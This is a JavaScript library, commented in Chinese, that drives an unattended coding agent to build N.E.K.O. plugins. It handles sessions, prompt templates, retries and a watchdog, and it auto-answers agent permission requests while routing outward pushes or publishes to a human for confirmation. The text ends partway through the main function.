/**
 * wb-agent-lib - 无人值守 Agent 驱动核心(N.E.K.O. 附属工作台)
 *
 * 支持两种引擎协议:
 *  - v1(bun dev serve): 端点无前缀,每请求 ?directory= 路由,无鉴权,prompt 为 {model,parts}
 *  - v2(opencode-cli.exe 编译版): 端点带 /api 前缀,Basic 鉴权,prompt 为 {text},按进程 cwd 路由
 *
 * driveAgent({text, dir, model, server, timeout, auth}):
 *   1. 创建会话 2. 切模型 3. 发任务 4. 订阅事件流自动应答权限/提问 5. 等空闲,返回结构化结果
 *
 * server 传 "http://host:port" → v1;传 {server, auth} 对象 → v2。
 */

import { join, dirname, delimiter } from "node:path"
import { readdirSync, statSync, existsSync, readFileSync, writeFileSync, unlinkSync } from "node:fs"
import { spawn } from "node:child_process"

/**
 * @typedef {{text: string, dir: string, model?: string, server?: string, auth?: string, timeout?: number, noProgressSec?: number, heartbeat?: boolean, sessionID?: string, mode?: "build"|"plan", signal?: AbortSignal}} DriveOptions
 * @typedef {{ok: boolean, sessionId: string, idle: boolean, error: string|null, stats: {permissions: number, questions: number}, reply: string|null, artifacts: string[]}} DriveResult
 */

function basicAuth(auth) {
  return "Basic " + Buffer.from(auth).toString("base64")
}

function makeClient(server, auth, directory) {
  const v2 = Boolean(auth)
  const base = v2 ? `${server}/api` : server
  const headers = { "content-type": "application/json" }
  if (auth) headers.authorization = basicAuth(auth)
  // v1 的 bun dev serve 端点无前缀,靠每请求的 ?directory= 决定路由到哪个工作区(见文件头);
  // v2 走 /api 前缀、按进程 cwd 路由,不带这个参数
  const dirQuery = !v2 && directory ? `directory=${encodeURIComponent(String(directory))}` : ""
  const withDir = (path) => {
    if (!dirQuery) return path
    return `${path}${path.includes("?") ? "&" : "?"}${dirQuery}`
  }
  const call = async (path, init = {}) => {
    const res = await fetch(`${base}${withDir(path)}`, { ...init, headers: { ...headers, ...(init.headers || {}) } })
    const body = await res.text()
    let json = null
    try { json = JSON.parse(body) } catch {}
    return { status: res.status, json, body }
  }
  return { v2, call, withDir }
}

/** 扫描工作区根目录,返回任务开始后新产出的 .neko-plugin / .neko-bundle 文件 */
function scanArtifacts(dir, sinceMs) {
  try {
    return readdirSync(dir)
      .filter((f) => f.endsWith(".neko-plugin") || f.endsWith(".neko-bundle"))
      .map((f) => {
        const full = join(dir, f)
        return { full, mtime: statSync(full).mtimeMs }
      })
      .filter((x) => x.mtime >= sinceMs - 2000)
      .sort((a, b) => b.mtime - a.mtime)
      .map((x) => x.full)
  } catch {
    return []
  }
}

/** 任务收尾展示「已修改的文件」:工作区内任务开始后新增/改动的文件(相对路径,按时间序)。
 *  排除构建产物(.neko-plugin 等,由 scanArtifacts 单列)、缓存/依赖目录与日志噪声 */
const MOD_SKIP_DIRS = new Set([".git", ".opencode", "node_modules", "__pycache__", ".pytest_cache", "runtime", ".venv", "venv", "dist", "build"])
export function scanModifiedFiles(dir, sinceMs) {
  const out = []
  const walk = (rel) => {
    let entries
    try {
      entries = readdirSync(rel ? join(dir, rel) : dir, { withFileTypes: true })
    } catch {
      return
    }
    for (const e of entries) {
      const r = rel ? `${rel}/${e.name}` : e.name
      if (e.isDirectory()) {
        if (MOD_SKIP_DIRS.has(e.name)) continue
        walk(r)
        continue
      }
      if (/\.(neko-plugin|neko-bundle|pyc|pyo|log|tmp|swp)$/.test(e.name)) continue
      try {
        const mtime = statSync(join(dir, r)).mtimeMs
        if (mtime >= sinceMs - 2000) out.push({ rel: r, mtime })
      } catch {}
    }
  }
  walk("")
  out.sort((a, b) => a.mtime - b.mtime)
  return out.map((x) => x.rel)
}

// ---------- 模型无响应重试策略 ----------
// 只重试「值得重试且没有任何产出」的失败:
//   · 看门狗判定无响应(模型/接口吊住)、等待超时、本轮没生成任何回复
//   · 连接类错误(引擎半死、网络断开)
// 不重试:用户主动停止、已经产出回复/文件(否则重复干活、重复扣费)、
//         密钥错/鉴权失败/额度耗尽/模型不存在这类确定性错误(重试只会白等)。
const RETRY_HOPELESS = /(401|403|unauthor|invalid[^,]{0,20}(key|token)|api[\s_-]?key|密钥|quota|余额|欠费|insufficient|billing|payment|model[^,]{0,24}not[^,]{0,12}found|\b404\b)/i

/**
 * 判断一次失败要不要自动重试。
 * @param {object} o
 * @param {number} o.attemptsMade   已经尝试过几次(本次失败是第几次)
 * @param {number} o.maxRetries     最多重试几次(0 = 关闭)
 * @param {object|null} o.result    驱动层返回(抛错时传 null)
 * @param {string} [o.error]        抛出的异常文本(result 为 null 时必填)
 * @param {boolean} [o.aborted]     用户是否点了停止
 * @param {number} [o.baseDelayMs]  首次退避基数(默认 3s,之后翻倍,上限 30s)
 * @returns {{waitMs:number, kind:"no-response"|"connection"|"error", reason:string}|null}
 */
export function planModelRetry(o = {}) {
  const attemptsMade = Math.max(1, Math.floor(Number(o.attemptsMade) || 1))
  const maxRetries = Math.max(0, Math.floor(Number(o.maxRetries) || 0))
  if (o.aborted) return null
  if (attemptsMade > maxRetries) return null // attemptsMade=1 且 maxRetries=0 → 不重试
  if (o.result && o.result.stopped) return null

  const raw = String(o.error ?? o.result?.error ?? "").trim()
  const failed = Boolean(o.error) || (o.result ? o.result.ok === false : true)
  if (!failed) return null // 成功,不用重试
  // 失败了但没有任何错误文本(CLI 退出码 0 却零输出、引擎空转)= 典型的「静默无响应」,
  // 不能因为没字可匹配就放过,继续重试
  if (raw && RETRY_HOPELESS.test(raw)) return null

  // 已经有产出就别重试:回复/产物/改动文件都算「干过活了」
  if (o.result) {
    const hasWork =
      Boolean(o.result.reply) ||
      (Array.isArray(o.result.artifacts) && o.result.artifacts.length > 0) ||
      (Array.isArray(o.result.modifiedFiles) && o.result.modifiedFiles.length > 0)
    if (hasWork) return null
  }

  const kind = !raw || /模型服务已[^,]{0,8}秒|没有生成新回复|等待超时|timed?\s?out|ETIMEDOUT|timeout/i.test(raw)
    ? "no-response"
    : /Unable to connect|fetch failed|ECONNREFUSED|ECONNRESET|socket hang up|network|EPIPE|连接/i.test(raw)
      ? "connection"
      : "error"

  const base = Math.max(500, Math.floor(Number(o.baseDelayMs) || 3000))
  const waitMs = Math.min(30_000, base * Math.pow(2, attemptsMade - 1))
  return { waitMs, kind, reason: raw.slice(0, 200) }
}

// ---------- 用户长期记忆 ----------
/**
 * 把用户自定义的长期偏好拼成提示词块。
 * 只做格式化和长度保护,不做存储;存储与增删由 wb-studio 负责。
 * @param {Array<{text:string}|string>} items
 * @param {{maxChars?:number}} [opts]
 * @returns {string} 无内容时返回空串(调用方直接拼接,不用判断)
 */
export function formatUserMemory(items, opts = {}) {
  const maxChars = Math.max(200, Math.floor(Number(opts.maxChars) || 2000))
  const list = (Array.isArray(items) ? items : [])
    .map((x) => String((x && typeof x === "object" ? x.text : x) || "").trim())
    .filter(Boolean)
  if (!list.length) return ""
  const head = "【用户长期偏好(必须遵守)】"
  const foot = "(以上是用户明确要求长期记住的个性化设计偏好;做插件时必须遵守,与本轮需求冲突时以本轮需求为准)"
  const lines = []
  for (const raw of list) {
    // 按码点截断:直接 slice 会把 emoji/生僻字的代理对劈成两半,提示词里出现乱码
    const clipped = Array.from(raw.replace(/\s+/g, " ")).slice(0, 300).join("")
    const line = `${lines.length + 1}. ${clipped}`
    const next = lines.length ? `${lines.join("\n")}\n${line}` : line
    if (head.length + next.length + foot.length + 4 > maxChars) break
    lines.push(line)
  }
  if (!lines.length) return ""
  return `${head}\n${lines.join("\n")}\n${foot}\n\n`
}

/**
 * @param {DriveOptions} opts
 * @returns {Promise<DriveResult>}
 */
// ---------- 许愿解析:把一句大白话拆成可执行的结构 ----------
// 目的不是"读懂所有中文",而是让模型少问废话、少自己瞎猜:
// 能推断的给出默认值并让它汇报,推断不了的才提问。
const WISH_SIGNALS = [
  // 注意:只有出现「提醒/定时/闹钟」这类核心词才算定时插件;
  // 「每天记账」里的"每天"只是频率,不能把记账误会成提醒。
  ["timer", /提醒|闹钟|定时|倒计时|打卡|准点|每隔|日程|纪念日/],
  ["freq", /每天|每周|每小时|每分钟|每隔|每天|每日/],
  ["storage", /记一笔|记一下|记下|记账|帐本|账本|笔记|记录|备忘|清单|收藏|整理|待办|历史|统计|收集|花费|开销|收支|花了多少/],
  ["ui", /面板|界面|窗口|图表|看板|仪表盘|可视化|页面|按钮/],
  ["network", /天气|新闻|汇率|翻译|接口|API|api|网页|抓取|爬|搜索|查询/],
  ["command", /执行|运行|打开|命令|脚本|终端|快捷键/],
  ["startup", /开机|启动时|上线|欢迎|问候|打招呼/],
]

function parseIntervalSeconds(text) {
  const s = String(text || "")
  const cn = { 一: 1, 两: 2, 二: 2, 三: 3, 四: 4, 五: 5, 六: 6, 七: 7, 八: 8, 九: 9, 十: 10 }
  const toNum = (v) => (/^\d+$/.test(v) ? Number(v) : cn[v] || 0)
  const m = s.match(/每(?:隔)?\s*(\d+|半|[一二两三四五六七八九十]+)?\s*(秒钟|秒|分钟|分|小时|钟头|天)\s*(半)?/)
  if (m) {
    const n = m[1] === "半" ? 0.5 : toNum(m[1] || "1")
    const unit = m[2]
    let sec = n * (unit === "天" ? 86400 : /小时|钟头/.test(unit) ? 3600 : /分钟|分/.test(unit) ? 60 : 1)
    if (m[3] === "半") sec += (unit === "天" ? 43200 : /小时|钟头/.test(unit) ? 1800 : 30)
    if (sec > 0) return Math.round(sec)
  }
  if (/每小时/.test(s)) return 3600
  if (/每分钟/.test(s)) return 60
  if (/每天/.test(s)) return 86400
  if (/每周/.test(s)) return 604800
  return 0
}

/**
 * 把用户的愿望解析成结构化画像。
 * @param {string} wish
 * @returns {{kind:string, trigger:string, intervalSec:number, storage:boolean, ui:boolean, network:boolean, command:boolean, startup:boolean, defaults:string[]}}
 */
export function analyzeWish(wish) {
  const text = String(wish || "")
  const has = Object.fromEntries(WISH_SIGNALS.map(([k, re]) => [k, re.test(text)]))
  const kind = has.timer ? "reminder" : has.storage ? "notes" : has.network || has.command ? "tool" : has.startup ? "greeting" : "other"
  // 只有「提醒类」才需要间隔;记账/笔记里的"每天"只是描述频率,不用换算成秒
  const intervalSec = has.timer ? parseIntervalSeconds(text) : 0
  const trigger = has.startup && !has.timer ? "startup" : has.timer ? "interval" : "manual"
  const defaults = []
  if (has.timer && !intervalSec) defaults.push("没说间隔 → 先按每小时(3600 秒)做,汇报里写清楚")
  if (has.timer && intervalSec && /小时|分钟|天/.test(text)) defaults.push(`间隔换算成 ${intervalSec} 秒写进代码,别用分钟/毫秒混写`)
  if (has.storage) defaults.push("数据默认存 self.data_path('data.json'),重启不丢")
  if (has.ui) defaults.push("要做界面就按 hosted-ui 注册面板,别只在后台打印")
  if (has.network) defaults.push("外部接口默认 10 秒超时 + 中文兜底文案")
  if (has.command) defaults.push("执行命令默认异步 + 30 秒超时 + 输出截断")
  return {
    kind,
    trigger,
    intervalSec,
    storage: has.storage,
    ui: has.ui,
    network: has.network,
    command: has.command,
    startup: has.startup,
    defaults,
  }
}

const KIND_LABEL = { reminder: "定时提醒", notes: "记录存储", tool: "工具/外部能力", greeting: "启动问候", other: "其他/自定义" }
const TRIGGER_LABEL = { interval: "定时(按间隔自己跑)", startup: "启动时跑一次", manual: "手动/对话触发" }

function wishProfileBlock(wish) {
  const p = analyzeWish(wish)
  const bits = [
    `类型:${KIND_LABEL[p.kind] || p.kind}`,
    `触发:${TRIGGER_LABEL[p.trigger] || p.trigger}`,
    p.intervalSec ? `间隔:${p.intervalSec} 秒` : "",
    `存储:${p.storage ? "需要落盘" : "不需要"}`,
    `界面:${p.ui ? "需要" : "不需要"}`,
    `联网:${p.network ? "需要" : "不需要"}`,
  ].filter(Boolean).join(" | ")
  const lines = ["【需求解析(系统预判,供参考;和愿望原话冲突时以愿望为准)】", "- " + bits]
  if (p.defaults.length) lines.push("- 默认值(愿望没说清就按这个做,并在汇报里说明):" + p.defaults.join(";"))
  return lines.join("\n") + "\n\n"
}

/**
 * 许愿式编程的主提示词。纯函数,便于单测与快照。
 * @param {string} wish 用户原话
 * @param {"build"|"plan"} mode
 * @param {number} askCount 本会话已提问次数
 * @param {string} memory 压缩后的历史摘要
 * @param {string} userMemory 用户长期偏好块
 * @param {string} expertBlock 专家会诊模式块(空串=未启用)
 */
export function buildWishPrompt(wish, mode, askCount = 0, memory = "", userMemory = "", expertBlock = "") {
  const memBlock = memory
    ? `【更早对话的记忆摘要(上下文已压缩)】\n${memory}\n\n(以上是更早内容的摘要,直接在此基础上继续;不要复述摘要本身)\n\n`
    : ""
  const userMemBlock = userMemory ? String(userMemory) : ""
  const expert = expertBlock ? String(expertBlock).trim() + "\n\n" : ""
  const profile = wishProfileBlock(wish)
  if (mode === "plan") {
    const left = Math.max(0, 3 - askCount)
    return memBlock + userMemBlock + expert + [
      "【用户的愿望/当前消息】" + wish,
      "",
      "现在是「先出方案」模式:不写代码、不改文件、不执行命令,只负责把需求聊清楚并给出方案。用户是零基础小白。",
      "",
      "你的工作方式(严格遵守):",
      "1. 先判断这个愿望说得够不够细(知不知道要做什么、什么时候触发)。够细就直接出方案,别纠缠。",
      "2. 不够细 → 每轮只问一个问题,并按下面的格式附带 2-4 个候选答案(换成真实候选,每行一个;选项要短、大白话、点一下就能答):",
      "   [[WB-Q]]",
      "   候选答案一",
      "   候选答案二",
      "   候选答案三",
      "   其他",
      "   [[/WB-Q]]",
      "   问题正文写在标记块外面,讲清为什么问、每个选项什么意思;禁止技术术语。最后一项固定写「其他」(不用加括号说明,前端会在它旁边配一个输入框供用户直接打字)。",
      left > 0
        ? `3. 纪律:本会话已经问过 ${askCount} 个问题,最多再问 ${left} 个;问满 3 个必须停止提问,按最合理的理解直接出方案。`
        : "3. 纪律:本会话已经问满 3 个问题了,这一轮必须停止提问,直接按最合理的理解出方案。",
      "4. 用户说「别问了 / 直接给方案 / 差不多了」→ 立即停止提问,直接出方案。",
      "5. 用户是在修改或补充上一版方案 → 不重新提问,直接给更新版。",
      "6. 方案必须讲清四件事:什么时候触发、数据存哪、要不要界面、失败怎么办。",
      "7. 正文全大白话(插件叫什么、干什么、怎么用、分几步做),末尾单独一行写 [[WB-PLAN]]。禁止技术术语。",
      "",
      profile + "(以上解析只用于减少提问,不要把术语念给用户听)",
    ].join("\n")
  }
  return memBlock + userMemBlock + expert + [
    "【用户的愿望】" + wish,
    "",
    profile + [
      "这是一位零基础小白许的愿,请把它做成能通过校验、能实际用的 N.E.K.O. 插件:",
      "1. 模板:reminder=定时提醒 / notes=记录存储 / hello_world=其他;类名=核心功能+Plugin,PLUGIN_ID 用小写下划线英文。",
      "2. 生成后必须让 wb-plugin verify 全绿(error 清零)再交付,最多 5 轮;遵守 `packs/neko-plugin/rules.json` 的 `x_hard_rules` 全部条目(R 号与条数以该文件为准,不要在提示词里抄数字)。",
      "3. 默认直接开工:小歧义按最常见理解做,汇报时说明。",
      "4. 只有「关键信息缺失、猜错会大返工」才允许停下来问(分不清提醒还是记录、不知道触发方式、不知道要不要界面)。提问规则:",
      askCount > 0
        ? "   - 本会话你已经问过一次了,这一轮必须直接开工,不许再提问。"
        : "   - 本会话最多问 1 个问题,问完必须开工,不要再追问;",
      "   - 用下面格式(问题正文写在标记块外,大白话):",
      "     [[WB-Q]]",
      "     候选一",
      "     候选二",
      "     其他",
      "     [[/WB-Q]]",
      "   - 选项 2-4 个,每个都短;最后一项固定「其他」(不用加括号说明,前端自带输入框);用户答完直接开工,不要复述确认。",
      "",
      "【交付验收(逐条自检,缺一条都不算完成)】",
      "1. 触发方式与愿望一致:在 N.E.K.O. 里能按愿望说的时间/方式跑起来;",
      "2. 时间单位只用秒,换算写进注释,不要分钟毫秒混用;",
      "3. 需要保存的数据用 self.data_path(...) 落 JSON,重启不丢;",
      "4. 外部请求失败给中文兜底文案,不要把异常直接甩给用户;",
      "5. 面向用户的文字全中文,不留 TODO/pass 占位;",
      "6. verify 全绿,并给出 3 步使用说明。",
      "",
      "【常见翻车点(不要犯)】",
      "- 硬编码 C://// 绝对路径;用 time.sleep 阻塞主流程;在 import 阶段发网络请求。",
      "",
      "5. 最后用中文说人话汇报:插件叫什么、干什么、什么时候触发、怎么装(下载 .neko-plugin → N.E.K.O. 插件管理器导入 → 启动);最后一行写「我替你定的默认:…」。",
    ].join("\n"),
  ].join("\n")
}

// 等真人点头:超时/任务停止/界面没回话一律返回 null(调用方按拒绝处理),绝不无限挂住任务
const APPROVE_TIMEOUT_MS = 300000
async function askUser(fn, info, signal) {
  if (typeof fn !== "function") return null
  return await new Promise((res) => {
    let done = false
    const finish = (v) => {
      if (done) return
      done = true
      clearTimeout(timer)
      try { if (signal) signal.removeEventListener("abort", onAbort) } catch {}
      res(v === undefined ? null : v)
    }
    const onAbort = () => finish(null)
    const timer = setTimeout(() => finish(null), APPROVE_TIMEOUT_MS)
    try { if (signal) signal.addEventListener("abort", onAbort, { once: true }) } catch {}
    Promise.resolve()
      .then(() => fn(info))
      .then((v) => finish(v))
      .catch((e) => {
        console.warn("[wb-agent] 请用户确认失败(按拒绝处理):", e && e.message ? e.message : e)
        finish(null)
      })
  })
}

export async function driveAgent(opts) {
  const SERVER = opts.server || "http://127.0.0.1:4096"
  const client = makeClient(SERVER, opts.auth, opts.dir)
  const TIMEOUT = opts.timeout ?? 1500
  // 无进展看门狗:引擎侧连续 N 秒没有任何事件(模型卡死/接口吊住)就自动中止,
  // 不再傻等到总超时(实测踩过:引擎请求吊死,用户白等 24 分钟才看到「等待超时」)。
  // 慢中转+长思考的合法响应也可能几分钟没有新事件(服务端缓冲),默认给足 6 分钟
  const STALL_MS = (opts.noProgressSec ?? 360) * 1000

  // 1. 复用或创建会话(opts.sessionID 传引擎会话 id → 同一会话连续记忆;失效则自动新建)
  let sessionID = opts.sessionID || null
  if (sessionID) {
    try {
      const check = await client.call(`/session/${sessionID}`)
      if (check.status !== 200) sessionID = null
    } catch {
      sessionID = null
    }
  }
  if (!sessionID) {
    const created = await client.call("/session", { method: "POST", body: "{}" })
    const createdData = client.v2 ? created.json?.data : created.json
    if (created.status !== 200 || !createdData?.id) {
      throw new Error(`创建会话失败: ${created.status} ${created.body?.slice(0, 200)}`)
    }
    sessionID = createdData.id
  }

  // 2. 切模型(v1: prompt 带 model;v2: 独立 /model 端点)
  const [providerID, modelID] = (opts.model || "sensenova/kimi-k3").split("/")

  const startedAt = Date.now()
  const controller = new AbortController()
  const status = { idle: false, idleAt: 0, permissions: 0, questions: 0, autoRetries: 0, lastActivityAt: Date.now(), approvals: [] }
  const errors = []
  const finalTexts = []
  // 等用户确认期间刷活:不然「无进展看门狗」会把「她在看弹窗」当成模型没响应而误杀任务
  const withHeartbeat = (p) => {
    const tick = setInterval(() => { status.lastActivityAt = Date.now() }, 15000)
    const stop = () => clearInterval(tick)
    p.then(stop, stop)
    return p
  }

  // 3. 事件流(断线重连):自动应答权限/提问,收集最终文本与空闲状态
  let streamDead = false
  const connectEvents = async () => {
    while (!status.idle && !streamDead) {
      try {
        const res = await fetch(client.v2 ? `${SERVER}/api/event` : `${SERVER}${client.withDir("/event")}`, {
          signal: controller.signal,
          headers: client.v2 ? { authorization: basicAuth(opts.auth) } : {},
        })
        const reader = res.body.getReader()
        const decoder = new TextDecoder()
        let buf = ""
        while (true) {
          const { done, value } = await reader.read()
          if (done) break
          buf += decoder.decode(value, { stream: true })
          let idx
          while ((idx = buf.indexOf("\n")) >= 0) {
            const line = buf.slice(0, idx).trim()
            buf = buf.slice(idx + 1)
            if (!line.startsWith("data:")) continue
            let evt
            try { evt = JSON.parse(line.slice(5).trim()) } catch { continue }
            const t = evt.type
            const p = client.v2 ? evt.data || {} : evt.properties || {}

            // 会话相关的任何事件都算「有进展」(模型流/工具/权限/错误),供无进展看门狗判断。
            // 实测:模型流式事件的 sessionID 藏在多层结构里,逐路径列举会漏;
            // 慢模型长思考时看门狗会把「正在干活」误判成「无响应」而误杀任务,故对
            // message.*/permission.* 类事件再做一次全文兜底匹配
            const evtStr =
              typeof t === "string" && (t.startsWith("message.") || t.startsWith("permission.") || t.startsWith("step."))
                ? JSON.stringify(p)
                : ""
            if (
              p.sessionID === sessionID || p.part?.sessionID === sessionID ||
              p.info?.sessionID === sessionID || p.message?.sessionID === sessionID ||
              (evtStr && evtStr.includes(sessionID))
            ) {
              status.lastActivityAt = Date.now()
            }

            if (t === "permission.asked" && p.sessionID === sessionID) {
              status.permissions++
              // 应答路由以引擎二进制路由串为准:POST /api/session/:sessionID/permission/:requestID/reply
              // body {reply:"once"|"always"|"reject", message?},成功=204。
              // 应答必须确认成功:引擎收到应答才放行工具,应答丢了=工具永久挂起、整个任务静默停摆
              // (实测踩过:client.call 不为非 2xx 抛错,旧 .catch 兜底是死代码)。
              const pid = String(p.id || p.requestID || "")
              // 外发写(push/gh 写远端/外网 POST)不再无脑放行:有界面就等真人点,没界面就拒绝
              const plan = classifyPermission(p, typeof opts.confirmPermission === "function")
              ;(async () => {
                let reply = plan.reply
                if (plan.sandbox) {
                  // 试运行沙箱的脚本:直接拒绝,也记一条让用户在对话里看得见「这条被拦下了(没执行)」
                  status.approvals.push({ id: pid, kind: "permission", what: plan.sandbox.why, detail: plan.sandbox.evidence, reply: "reject", sandbox: true, at: Date.now() })
                  console.warn("[wb-agent] 试运行沙箱的脚本被判定层拦下(没执行):" + plan.sandbox.evidence.slice(0, 160))
                }
                if (reply === "confirm") {
                  // 等用户点头期间要给看门狗「有进展」信号:她在那儿想,不是模型没响应
                  const ans = await withHeartbeat(askUser(opts.confirmPermission, {
                    kind: "permission", id: pid, sessionID, title: "Agent 想执行会写到仓库外的命令",
                    reason: plan.outward.why, detail: plan.outward.evidence, choices: ["once", "always"],
                  }, controller.signal))
                  reply = ans === "always" ? "always" : ans === "once" ? "once" : "reject"
                  status.approvals.push({ id: pid, kind: "permission", what: plan.outward.why, detail: plan.outward.evidence, reply, at: Date.now() })
                  if (reply === "reject") console.warn("[wb-agent] 外发写操作未获确认,已拒绝:" + plan.outward.evidence.slice(0, 160))
                }
                for (let round = 0; round < 3; round++) {
                  try {
                    // 拒绝时把原因回给 Agent:试运行沙箱那条要告诉它去面板点按钮,外发写沿用原来那句
                    const body = reply === "reject"
                      ? { reply, message: plan.message || "工坊规则:往仓库外发布/推送的动作需要用户在页面上逐次确认,已拒绝。请改为在回答里说明需要用户确认,并继续其余工作。" }
                      : { reply }
                    const r = await client.call(`/session/${sessionID}/permission/${pid}/reply`, {
                      method: "POST",
                      body: JSON.stringify(body),
                    })
                    if (r.status >= 200 && r.status < 300) return
                  } catch {}
                  await new Promise((r) => setTimeout(r, 700))
                }
                errors.push(`权限应答失败,工具可能被挂起:${pid}`)
              })()
            }
            if (t === "question.asked" && p.sessionID === sessionID) {
              status.questions++
              // 提问应答同样以引擎路由串为准:POST /api/session/:sessionID/question/:requestID/reply
              // body {answers:[[选项label],…]}(每题一个数组、按题序),成功=204
              // 普通提问:每题自动选第一项(常见就是「按默认继续」);
              // 但问到「要不要推送/发布」这类外发写时:有界面就交给用户点,没界面则挑「不/先不」的选项,
              // 绝不能把「选第一项」当成用户同意往外发。
              const qid = String(p.id || p.requestID || "")
              const qplan = classifyQuestionReply(p, typeof opts.confirmQuestion === "function")
              ;(async () => {
                let answers = qplan.answers
                if (qplan.confirm) {
                  const picked = await withHeartbeat(askUser(opts.confirmQuestion, {
                    kind: "question", id: qid, sessionID, title: "Agent 在问你是否要往仓库外发布",
                    reason: qplan.outward ? qplan.outward.why : "", detail: qplan.outward ? qplan.outward.evidence : "",
                    questions: (p.questions || []).map((q) => ({
                      question: String(q.question || q.header || q.text || "").slice(0, 300),
                      options: ((q.options || q.choices || []).map((o) => (typeof o === "string" ? o : o?.label || o?.name || "")).filter(Boolean)),
                    })),
                  }, controller.signal))
                  status.approvals.push({ id: qid, kind: "question", what: (qplan.outward && qplan.outward.why) || "", detail: (qplan.outward && qplan.outward.evidence) || "", reply: Array.isArray(picked) && picked.length ? "user" : "fallback", at: Date.now() })
                  if (Array.isArray(picked) && picked.length) answers = picked
                }
                for (let round = 0; round < 3; round++) {
                  try {
                    const r = await client.call(`/session/${sessionID}/question/${qid}/reply`, {
                      method: "POST",
                      body: JSON.stringify({ answers }),
                    })
                    if (r.status >= 200 && r.status < 300) return
                  } catch {}
                  await new Promise((r) => setTimeout(r, 700))
                }
                errors.push(`提问应答失败:${qid}`)
              })()
            }
            if (t === "session.error" && p.sessionID === sessionID) {
              const msg = client.v2
                ? (p.error?.message || p.error?.data?.message || p.error?.name || JSON.stringify(p.error))
                : (p.error?.data?.message || p.error?.name || String(p.error))
              errors.push(msg)
              // 限流/网关类瞬时错误:自动重试让 Agent 接着干(平台侧 429,最多 3 次,防配额耗尽时空转)
              if (/rate.?limit|429|tpm|rpm|overloaded|503|timeout/i.test(msg) && status.autoRetries < 3) {
                status.autoRetries++
                client.call(`/session/${sessionID}/prompt`, {
                  method: "POST",
                  body: JSON.stringify({ text: "继续", delivery: "queue" }),
                }).catch(() => {})
              }
            }
            // 文本增量(v1);v2 的 part 结构不同,最终回复直接拉历史消息
            if (!client.v2 && t === "message.part.updated" && p.part?.type === "text" && p.part.sessionID === sessionID) {
              const msgID = p.part.messageID
              if (msgID && !finalTexts.some((x) => x.msgID === msgID)) finalTexts.push({ msgID, text: "" })
              const slot = finalTexts.find((x) => x.msgID === msgID)
              if (slot) slot.text = p.part.text || slot.text
            }
            if (client.v2) {
              if (t === "session.idle" && p.sessionID === sessionID && !status.idle) {
                status.idle = true
                status.idleAt = Date.now()
              }
            } else if (t === "session.status" && p.sessionID === sessionID) {
              if (p.status?.type === "idle" && !status.idle) {
                status.idle = true
                status.idleAt = Date.now()
              } else if (p.status?.type !== "idle") {
                status.idle = false
              }
            }
          }
        }
      } catch (e) {
        if (controller.signal.aborted) return
        errors.push(`event stream: ${e.message}`)
      }
      if (!status.idle && !controller.signal.aborted) {
        await new Promise((r) => setTimeout(r, 2000))
      }
    }
  }
  const eventLoop = connectEvents()

  // 4. 发任务(agent 字段:build=可改文件;plan=只规划不改,引擎原生支持)
  // 发送前先兜底中断一次:上一任务若还占着会话(刚被停止/异常残留),
  // 新 prompt 会被引擎当 steer 排队永不执行(实测踩过)。abort 对空闲会话无害,404 也不影响
  if (client.v2) {
    await Promise.race([
      client.call(`/session/${sessionID}/abort`, { method: "POST" }).catch(() => {}),
      new Promise((r) => setTimeout(r, 4000)),
    ])
    await new Promise((r) => setTimeout(r, 800))
  }
  const agentName = opts.mode === "plan" ? "plan" : "build"
  const startedAtMs = Date.now() // 本轮起点:抓回复时只认这之后的新消息
  let sent
  if (client.v2) {
    // 会话级切模型,失败静默(保持引擎默认模型也能跑)
    await client
      .call(`/session/${sessionID}/model`, {
        method: "POST",
        body: JSON.stringify({ model: { id: modelID, providerID } }),
      })
      .catch(() => {})
    sent = await client.call(`/session/${sessionID}/prompt`, {
      method: "POST",
      body: JSON.stringify({ text: opts.text, agent: agentName }),
    })
  } else {
    const prompt = {
      ...(opts.model ? { model: { providerID, modelID } } : {}),
      agent: agentName,
      parts: [{ type: "text", text: opts.text }],
    }
    sent = await client.call(`/session/${sessionID}/prompt_async`, {
      method: "POST",
      body: JSON.stringify(prompt),
    })
  }
  if (!(sent.status === 200 || sent.status === 204)) {
    controller.abort()
    throw new Error(`发送任务失败: ${sent.status} ${sent.body?.slice(0, 300)}`)
  }

  // 5. 等空闲:事件流 idle + HTTP 复核(防幻影),或 /wait 阻塞端点兜底
  // opts.signal 中止支持:停止按钮触发,abort 引擎会话并结束等待
  const deadline = Date.now() + TIMEOUT * 1000
  let lastBeat = Date.now()
  let aborted = false
  let stalled = false
  const abortEngine = () => client.call(`/session/${sessionID}/abort`, { method: "POST" }).catch(() => {})
  const onAbort = () => {
    if (aborted) return
    aborted = true
    abortEngine()
  }
  if (opts.signal) {
    if (opts.signal.aborted) onAbort()
    else opts.signal.addEventListener("abort", onAbort)
  }
  try {
  // 可中断 sleep:abort 时立即醒来,不再等完 5 秒
  const sleepCancellable = (ms) => new Promise((r) => {
    const t = setTimeout(r, ms)
    if (opts.signal) opts.signal.addEventListener("abort", () => { clearTimeout(t); r() }, { once: true })
  })
  while (Date.now() < deadline) {
    if (aborted) break
    await sleepCancellable(5000)
    if (aborted) break
    // 无进展看门狗:连续 STALL_MS 没有任何会话事件 → 引擎侧卡死(模型请求吊住等),主动中止
    if (!status.idle && Date.now() - status.lastActivityAt > STALL_MS) {
      stalled = true
      abortEngine()
      break
    }
    if (client.v2) {
      try {
        // /wait 是引擎长轮询,会阻塞到会话空闲;给单次请求加超时,避免 abort 后挂住整个循环
        const w = await Promise.race([
          client.call(`/session/${sessionID}/wait`, { method: "POST" }),
          new Promise((r) => setTimeout(() => r(null), 10000)),
        ])
        if (w && w.status === 204) {
          // /wait 返回即空闲;再给事件流一点时间把最终文本送进来
          if (!status.idle) {
            status.idle = true
            status.idleAt = Date.now()
          }
          if (Date.now() - status.idleAt > 3000) break
        }
      } catch {}
      continue
    }
    if (status.idle && Date.now() - status.idleAt > 6000) {
      try {
        const st = await client.call("/session/status")
        const cur = st.json?.[sessionID]?.type
        if (cur && cur !== "idle") {
          status.idle = false
          continue
        }
      } catch {}
      break
    }
    if (opts.heartbeat && Date.now() - lastBeat > 60000) {
      lastBeat = Date.now()
      console.error(`[heartbeat] waiting... permissions=${status.permissions} errors=${errors.length}`)
    }
  }
  } finally {
    if (opts.signal) opts.signal.removeEventListener("abort", onAbort)
  }
  streamDead = true
  controller.abort()
  await eventLoop.catch(() => {})

  // v2: 拉历史消息,只认「本轮任务开始后」的新 assistant 消息:
  // ①不能拿上一轮的旧回复充数(否则本轮任务失败时,用户看到的是旧话,像"Agent 只会说一句话")
  // ②本轮 finish=error 的消息要提取真实原因(限流/密钥错等)反馈给用户
  // (/wait 确认空闲时最后一轮回复可能尚未落库,所以这里允许短轮询)
  let finalReply = null
